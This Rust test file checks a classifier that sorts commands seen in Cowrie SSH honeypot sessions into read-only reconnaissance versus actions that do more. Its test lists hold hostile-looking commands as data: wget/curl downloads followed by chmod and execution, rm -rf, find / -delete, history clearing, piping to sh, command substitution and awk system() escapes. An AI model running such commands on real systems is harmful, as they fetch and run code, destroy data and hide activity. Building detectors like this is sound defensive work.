use serde_json::json;

use super::*;

#[test]
fn commands_that_only_read() {
    for line in [
        "uname -a",
        "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5}'",
        "cd /tmp; ls -la; pwd",
        "id && whoami || echo none",
        "free -m 2>/dev/null; df -h >/dev/null 2>&1",
        "/bin/busybox cat /proc/mounts",
        "/bin/busybox PROBE",
        "awk -F: '{print $1}' /etc/passwd",
        "awk -F ':' -v n=1 '{print n}' /etc/passwd",
        "enable",
        "system",
        "shell",
        "sh",
        "config terminal",
        "which wget",
        "command -v curl",
        "echo -e '\\x41\\x42'",
        "echo \"a > b; rm x\"",
        "ps aux | grep ssh",
        "top -bn1 | head -5",
        "ip addr show",
        "ifconfig",
        "crontab -l",
        "date +%s",
        "hostname",
    ] {
        assert!(only_reads(line), "{line}");
    }
}

#[test]
fn anything_else_is_not_reading() {
    for line in [
        "wget http://192.0.2.1/x",
        "curl -O http://192.0.2.1/x",
        "chmod +x x",
        "./x",
        "/tmp/cat /etc/hostname",
        "rm -rf /tmp/x",
        "cp /bin/sh /tmp/x",
        "echo x > /tmp/x",
        "echo x >>/tmp/x",
        ">/tmp/.x",
        "cat /etc/hostname > /dev/shm/x",
        "cat < /etc/hostname",
        "echo $(rm x)",
        "echo \"`rm x`\"",
        "echo uname | sh",
        "cat x | bash",
        "sh x.sh",
        "sh -c 'rm x'",
        "/bin/busybox wget http://192.0.2.1/x",
        "uname -a; passwd",
        "history -c",
        "date -s 2000-01-01",
        "hostname other",
        "ifconfig eth0 down",
        "ip link set eth0 down",
        "env rm x",
        "mount /dev/sda1 /mnt",
        "dmesg -c",
        "awk 'BEGIN{system(\"id\")}'",
        "awk -i inplace '{print}' x",
        "awk -f p.awk x",
        "awk --file=p.awk x",
        "awk -E p.awk",
        "awk --exec p.awk",
        "awk -ilib '{print}' x",
        "awk -l ordchr '{print}' x",
        "find / -delete",
        "xargs rm",
        "somethingelse",
        "echo 'unclosed",
    ] {
        assert!(!only_reads(line), "{line}");
    }
}

fn record(eventid: &str, input: &str) -> serde_json::Value {
    json!({"event": {"sensor": "cowrie"}, "honeypot": {"eventid": eventid, "input": input}})
}

fn evidence(records: &[serde_json::Value]) -> Evidence {
    let mut evidence = Evidence::default();
    for r in records {
        evidence.add(r);
    }
    evidence
}

fn class_of(records: &[serde_json::Value]) -> Option<&'static str> {
    evidence(records).class(false, true).map(|c| c.class)
}

#[test]
fn a_session_that_only_looked_and_ended() {
    let records = [
        record("cowrie.login.success", ""),
        record("cowrie.command.input", "uname -a"),
        record("cowrie.command.failed", "enable"),
        record("cowrie.session.closed", ""),
    ];
    let class = evidence(&records).class(false, true).unwrap();
    assert_eq!(class.class, RECONNAISSANCE_ONLY);
    assert!(!class.confidence_note.is_empty());
}

#[test]
fn a_file_or_a_forward_is_more() {
    for eventid in [
        "cowrie.session.file_download",
        "cowrie.session.file_download.failed",
        "cowrie.session.file_upload",
        "cowrie.direct-tcpip.request",
    ] {
        let records = [record("cowrie.command.input", "uname"), record(eventid, ""), record("cowrie.session.closed", "")];
        assert_eq!(class_of(&records), Some(MORE_THAN_READING), "{eventid}");
    }
}

#[test]
fn no_command_no_class() {
    assert_eq!(class_of(&[record("cowrie.login.failed", ""), record("cowrie.session.closed", "")]), None);
    assert_eq!(class_of(&[record("cowrie.command.input", "  "), record("cowrie.session.closed", "")]), None);
}

#[test]
fn other_sensors_are_not_judged() {
    let other = json!({"event": {"sensor": "multipot"}, "honeypot": {"eventid": "cowrie.command.input", "input": "uname"}});
    assert_eq!(class_of(&[other]), None);
}

#[test]
fn what_is_not_known_is_not_judged() {
    let open = evidence(&[record("cowrie.command.input", "uname")]);
    assert_eq!(open.class(false, true).unwrap().class, NOT_JUDGED);
    let ended = evidence(&[record("cowrie.command.input", "uname"), record("cowrie.session.closed", "")]);
    assert_eq!(ended.class(true, true).unwrap().class, NOT_JUDGED);
    assert_eq!(ended.class(false, false).unwrap().class, NOT_JUDGED);
    // One command that does more settles it, open or not.
    let more = evidence(&[record("cowrie.command.input", "rm x")]);
    assert_eq!(more.class(false, false).unwrap().class, MORE_THAN_READING);
}
